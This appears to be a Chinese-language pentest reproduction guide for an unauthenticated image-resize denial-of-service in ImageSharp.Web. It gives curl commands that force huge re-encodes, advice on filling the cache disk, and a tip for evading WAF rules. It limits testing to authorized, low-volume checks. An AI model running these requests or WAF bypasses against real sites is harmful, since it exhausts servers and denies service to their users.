# ImageSharp.Web 媒体处理命令零鉴权 → 图片重编码资源耗尽（CWE-770 / CWE-400）

## 一、指纹与前置判定

命中该中间件的特征（响应头/URL 形态）：
- 图片 URL 形如 `/media/<hash>/<filename>`（ImageSharp.Web 最常见的前缀形态，`<hash>` 是内容/路径散列目录）；
- `Etag` 是形如 `"1dc3df370040117"` 的十六进制串，**带处理参数时 Etag 会变化**；
- 处理命令参数名：`width` / `height` / `rmode` / `rsampler` / `format` / `quality` / `bgcolor` / `anchor` / `mode`；
- 任意一张图片地址都能从页面 HTML、CSS 或 JS bundle 里直接扒到，`<hash>` 不需要猜。

可利用前提（三条缺一不可）：
1. 目标匿名可达，无需 Cookie / Token；
2. 处理命令**未启用 HMAC 签名**（ImageSharp.Web 的 `ImageSharpMiddlewareOptions.UseHMAC` 默认未开时即为零鉴权）；
3. 存在任一可访问的 media 图片，且前置 WAF（FortiWeb / Cloudflare 等）未对该参数组合拦截。

## 二、复现步骤（每一步都带判据）

```bash
T='https://<TARGET>'
M="$T/media/<hash>/<file>.png"        # 从页面里扒到的真实图片地址

# ① 基线：记录原始字节数与真实尺寸，作为放大比对照
curl -sS -o base.bin -w '%{http_code} %{size_download} %{time_total}\n' "$M"
file base.bin                          # 例：PNG image data, 398 x 234

# ② 证明处理命令匿名生效（无 hmac）：尺寸与 Etag 都必须变
curl -sS -D h100.txt -o w100.bin -w '%{http_code} %{size_download} %{time_total}\n' \
     "$M?width=100"
file w100.bin                          # 期望：PNG image data, 100 x <等比高>
grep -i etag h100.txt                  # 期望：与 ① 的 Etag 不同

# ③ 单请求放大（核心 DoS 原语）
curl -sS -o big.bin -w '%{http_code} %{size_download} %{time_total}\n' \
     "$M?height=4999"
file big.bin                           # 期望：PNG 8503 x 4999（本例 7.5MB / 17.8s）

# ④ 探测维度上限（决定最大放大倍数，也确认是否只有单一硬上限）
curl -sS -o wmax.bin -w '%{http_code} %{size_download} %{time_total}\n' "$M?width=4999"
curl -sS -o over.bin -w '%{http_code} %{size_download} %{time_total}\n' "$M?width=5000"  # 超限常回落原图

# ⑤ 转码命令同样匿名可用（缓存/磁盘放大面）
curl -sS -D - -o f.webp "$M?format=webp" | grep -i content-type   # 期望：image/webp
```

**命中判据（三条同时成立才算成立）**：
1. `?width=` / `?height=` 请求返回 200 且 `file`（或 `identify`）实测像素尺寸改变；
2. 响应头 `Etag` 随参数改变；
3. 处理耗时随目标尺寸线性上升，达到数秒 ~ 数十秒量级（单请求即可观测，无需并发）。

## 三、影响面

- 单个匿名 GET 即触发最大 5000×5000 量级（本例 8503×4999 = 42.5M 像素）解码 + 缩放 + 重编码；响应体放大 100 倍以上（70KB → 7.5MB），服务端 CPU 占用 17~37s。
- 长任务占满 ASP.NET Core 线程池后，正常请求排队超时（应用池饥饿）。
- 每个唯一参数组合生成一份独立缓存文件（最大约 7.5MB），`format` / `quality` / `rmode` / `bgcolor` 组合可刷出大量缓存文件 → 磁盘填充。
- 重复同一 URL **不保证**命中"快速缓存"（实测同 URL 第二次仍 36.9s），少量并发即可显著影响可用性。

## 四、失败 / 误报的常见原因

1. **代理页假 200**：本机挂系统代理/代理池时会拿到代理返回的图片或 HTML。一律 `curl --noproxy '*'`，或 python `requests(trust_env=False)`。
2. **CDN 直接回原图**：部分 CDN 对 `width` 类参数做白名单或直接透传原图。判据看 `Etag` 与实测尺寸，不要只看 Content-Length。
3. **已启用 HMAC 签名**：URL 需形如 `?width=100&hmac=<sig>`，篡改参数会 400/403。此时不可利用（除非能拿到签名）。
4. **超限回落**：`width/height` 超过 MaxWidth/MaxHeight（常见 5000）时静默返回原图（200 且 Content-Length = 原图字节数）——这是**上限证据**，不是"处理失败"。本例 width=5000 回落、4999 生效。
5. **格式不支持**：`format=` 只对已注册编码器生效（png/jpeg/gif/webp/bmp/tga 常见）；未注册会 400 或回落原图。
6. **WAF 拦截**：FortiWeb/Cloudflare 可能拦超大尺寸参数。换 4998/4096/2048 等常见值，或改用 `height` 代替 `width` 绕过按参数名的规则。
7. **缓存命中导致耗时骤降**：看到 0.1s 返回要先确认是不是缓存副本，别拿它当"无影响"的证据。

## 五、操作纪律

单次验证 ①~⑤ 各 1 发足够；**不要并发压测**。若需评估可用性影响，最多 2~3 并发，并只在授权范围内执行、在报告中如实标注。